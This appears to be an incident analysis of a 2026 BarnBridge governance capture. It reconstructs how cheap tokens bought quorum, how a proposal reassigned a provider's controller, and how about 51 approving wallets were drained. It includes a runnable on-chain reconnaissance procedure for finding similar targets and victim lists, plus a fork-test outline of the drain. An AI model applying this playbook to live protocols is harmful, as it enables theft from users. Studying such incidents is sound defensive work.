BarnBridge — how the target is *found*, then the twelve minutes

§1 the recon procedure (the part that generalises), §2 what the recon returned here, §3 the fork test, §4 the payload,
§5 the drain, §6 the arithmetic, §7 the second proposal and the counter-attack, §8 provenance.

No attacker tooling was published. §1 is a reconstruction of the method this attack class requires, written as runnable
commands against public RPC — it is the procedure, not a claim about which script he used.

================================================================================
§1  Recon: five questions, in this order
================================================================================

**(1) Is the protocol still administered by something that can be bought?**

    # governance contract -> is it a token-vote system at all?
    cast call $GOV "votingPower(address)(uint256)" $ANY_HOLDER
    cast call $GOV "minQuorum()(uint256)"
    cast call $GOV "acceptanceThreshold()(uint256)"
    cast call $GOV "warmUpDuration()(uint256)" ; cast call $GOV "activeDuration()(uint256)"
    cast call $GOV "queueDuration()(uint256)"  ; cast call $GOV "getProposalCount()(uint256)"

    # who may change the thing that matters, straight from the source of the thing that matters
    cast call $PROVIDER "controller()(address)"
    cast call $CONTROLLER "dao()(address)"

If `dao()` resolves to the governance contract and governance is a token vote, the admin is for sale at whatever the token
costs. There is no second path.

**(2) What does a vote cost? — read the quorum formula, not the number**

    cast call $GOV "minQuorum()(uint256)"                # 40  (percent)
    cast call $BARN "bondStaked()(uint256)"              # denominator, LIVE
    # quorum = bondStaked * minQuorum / 100

Then price it:

    cast call $BOND "balanceOf(address)(uint256)" $UNIV2_PAIR
    cast call $UNIV2_PAIR "getReserves()(uint112,uint112,uint32)"
    # cost of quorum BOND = constant-product quote on the pair; re-check after every 1% bought,
    # because on a dead token you are the entire market

**(3) Who is still voting, and how did they vote last time?** — this is the step that decides whether it is free:

    cast logs --from-block $DEPLOY --address $BOND "Transfer(address,address,uint256)"
    cast call $BARN "bondStaked()(uint256)"              # total electorate, in tokens

    # every past proposal and its tally
    for i in $(seq 1 $(cast call $GOV "getProposalCount()(uint256)")); do
      cast call $GOV "proposals(uint256)(uint256,address,string,uint256,uint256,uint256,uint256,uint256)"
    done

    # and the raw logs for turnout: look for ProposalCreated -> Vote events on the same ids
    cast logs --from-block $DEPLOY --address $GOV "Vote(uint256,address,bool,uint256)"

What you are looking for is the number of votes, not the number of holders. If past proposals passed with ~60,000 of a
~150,000 staked supply and zero opposition, the majority you need is a quarter of the *staked* supply, not half of the
total.

**(4) Who has money parked behind an approval to the target?**

    # every approval ever granted to the provider / smartYield / controller
    cast logs --from-block $DEPLOY --address $USDC "Approval(address,address,uint256)" \
      --topic2 $(cast to-topic $PROVIDER)

    # for each owner: is the approval still live, and is there money behind it?
    for w in $OWNERS; do
      cast call $USDC "allowance(address,address)(uint256)" $w $PROVIDER
      cast call $USDC "balanceOf(address)(uint256)" $w
    done

`allowance > 0 AND balance > 0` is the victim list. In a live protocol this list is a normal part of doing business; in a
dead one it is an inventory. The size of the prize is `sum(min(allowance, balance))`.

**(5) Is the door actually unlocked?** — the two-line check that separates theory from money:

    cast call $GOV "state(uint256)(uint8)" $LAST_PROPOSAL      # Executed / Queued / Active
    cast call $PROVIDER "controller()(address)"                # still the honest controller?
    # then simulate the whole thing on a fork; see §3

Cheap way to sanity-check the entire thesis in one call: `cast call $PROVIDER "transferFees()" --from $RANDOM_EOA`. If it
does not revert, the sweep is permissionless and only the `controller` pointer stands between an attacker and the balance.

================================================================================
§2  What the recon returned for BarnBridge, July 2026

    quorum formula           bondStakedAtTs(snapshot) * 40 / 100      ← percentage of STAKE
    creation threshold       bondStaked() / 100                       ← percentage of STAKE
    staked BOND (live)       ~213,848 of 10,000,000 supply (2.14%)
    staked at #14 snapshot   ~146,010   → quorum 58,404.32
    BOND reachable on the only market: a Uniswap V2 BOND/USDC pair (0x6591c4bc…6ba244)
    price                    0.335 ETH bought ~32,795 BOND  ≈ $0.018/token
    cost of quorum           ~58,404 × $0.018 ≈ $1,050  (and less, if the pool is the only venue and you are the buyer)
    prize                    ~$776K of USDC behind ~50 live approvals
    ratio                    ~1 : 740

Every one of those numbers is derivable from public RPC before a single transaction is sent. The attack is a *purchase*, and
this is its price tag.

================================================================================
§3  The fork test
================================================================================

    // foundry.toml: rpc_endpoint = <archive node>
    uint256 constant FORK = 25_534_000;   // a few hundred blocks before execution

    function setUp() public { vm.createSelectFork(vm.envString("ETH_RPC"), FORK); }

    function test_costToOwnTheDao() public {
        uint256 stake = barn.bondStaked();
        uint256 quorum = stake * gov.minQuorum() / 100;         // 58,404e18 at this block
        uint256 cost   = quoteUniv2(bondUsdcPair, quorum);      // USDC needed to buy `quorum` BOND
        emit log_named_decimal_uint("USDC to reach quorum", cost, 6);
        assertLt(cost, 5_000e6);                                // true: ~$1,050
    }

    function testVictimInventory() public {
        // walk Approval(owner, provider, *) from deploy to fork, keep owners with allowance>0 && balance>0
        // => 51 owners once the drain block is reached, sum ≈ $774,943
    }

    function testEndToEnd() public {
        // 1. buy BOND on the pair, deposit into the Barn, lock 32,000
        // 2. gov.createProposal(targets=[provider], sigs=["setController(address)"], datas=[attackerProxy])
        // 3. warp warmUp + activeDuration + queueDuration, queue(), execute()
        // 4. for each victim: proxy -> provider._takeUnderlying(victim, min(allowance, balance))
        // 5. provider.transferFees()  -> attacker
        // assertGe(usdc.balanceOf(attacker), 700_000e6);
    }

The reason nobody ran this test in production is not that it is hard. It is that nobody had the protocol on a watchlist.

================================================================================
§4  The payload, as it appears in proposal #14

    targets   = [0xdaa037f99d168b552c0c61b7fb64cf7819d78310]        // the USDC CompoundProvider
    values    = [0]
    signatures= ["setController(address)"]
    calldatas = [abi.encode(0x<attacker-proxy>)]

    title:       something on the order of "proxy upgrade" / routine maintenance
    description: routine — and, per every account of it, unchallenged

    vote:        63,824.17 for, 0 against, quorum 58,404.32
    executed:    block 25,535,097, 2026-07-15 02:35:11 UTC

The attacker's proxy contract needed to implement exactly two things: a `setImplementation`-style upgrade hook for himself, and
a `feesOwner()` returning his EOA. `dao()` is only consulted by `setController` (which he never calls again) — everything
after the seizure reads `controller` and nothing else.

================================================================================
§5  The drain

    02:35:11  proposal #14 executes; provider.controller = attacker proxy
    02:39:47  tx 0xd191fe…895afb
                for each victim v in [51 addresses]:
                    proxy -> provider._takeUnderlying(v, min(allowance(v), balance(v)))
                provider.transferFees()        // permissionless; feesOwner() = attacker
              → 52 USDC Transfer events: 51 in, 1 out, $774,943 total, largest victim ~$125K
    02:52:35  776,600 USDC → ~415 ETH on Uniswap
    06:45:47  ETH to a holding address; unmoved at last report

Why it fits in one transaction and twelve minutes: there is no per-user signature, no per-user state change, no oracle, no
external call that can fail on one victim and stop the loop. `safeTransferFrom` either moves USDC or reverts — and for a
victim whose allowance or balance dropped to zero, the attacker simply skips them. The cost is gas, ~51 × 60k ≈ 3M gas.

================================================================================
§6  The arithmetic of the 51 pulls

    victims with live approval             ~50 (51 counted in the receipt; 92 approvals cited elsewhere)
    sum of min(allowance, balance)         $774,943  (blockful, from the receipt)
    largest single                         ~$125,000
    USDC → ETH                             776,600 → ~415 ETH
    attacker's gross                       $776,600 (BlockSec) / $774,943 (receipt)
    attacker's cost                        ~$600  (0.335 ETH → 32,795 BOND; $596-598; "~$625" with gas)
    total across #14 and #15               ~$860,686 (if #15's ten providers are counted)

The variance in the cost figure is instructive rather than confusing: $596 is the swap price, $625 adds gas, and the $2,243
figure from blockful counts **both** attacker wallets across seven purchases (100,633 BOND). Whether the DAO was captured for
$600 or $2,243 changes nothing about the ratio — both are three orders of magnitude below the prize.

================================================================================
§7  Proposal #15, and the counter-governance race

    2026-07-16 09:28:58  proposal #15 executes: ten more providers reassigned to an attacker controller,
                         covering USDC, DAI, USDT, GUSD and RAI across Compound- and Aave-backed markets
    within ~24-48h       other BOND holders buy and stake to outvote him:
                           total staked   ~213,848 → ~363,849 BOND
                           "rescue" pair  ~249,854 voting power
                           attacker       ~197,792 voting power
                         margin: ~52,000 BOND ≈ $1,000 at incident prices

The sequel is the most uncomfortable fact in this folder. The attacker executed a second proposal *the next morning* with a
larger payload, and what limited the damage to the first drain was not a defence — it was that only 51 approvals had money
behind them on the USDC provider. The counter-campaign that eventually outvoted him was funded by volunteers, needed to
nearly double the staked supply, and won by roughly a thousand dollars' worth of tokens. That is not a security posture.

================================================================================
§8  Provenance

    source-quoted (verbatim)  CompoundProvider.setController / _takeUnderlying / transferFees; Governance._getCreationThreshold /
                              _getQuorum / _getAcceptanceThreshold; Parameters.sol defaults (src.md)
    on-chain, reported        proposal ids #14/#15, execution blocks and timestamps, tx 0xd191fe…895afb, the 52-event
                              receipt, provider 0xdaa0…8310, the Uniswap V2 pair 0x6591c4bc…6ba244, 776,600 / $774,943 /
                              $776,575, the 415 ETH conversion, the first ETH move at 06:45:47
                              (BlockSec, blockful, Certora/Martin Marchev, amlcrypto.io, softstack, Weiss)
    reported but not on-chain  the exact deployed governance durations (2/3/2 days) — `onlyDAO` setters, not in the repo;
                              the "~43% of voting power" and "92.6% of staked" figures, which are two different denominators
    derived here              the 1:740 cost-to-prize ratio in §2; the "quorum is a fraction of stake, so exits lower the bar"
                              restatement; the ~3M gas estimate; the §7 margin comparison
    not claimed               whether the two attacker wallets are the same operator (blockful's reading, plausible, unproven);
                              who the "rescue" buyers are beyond their on-chain stake
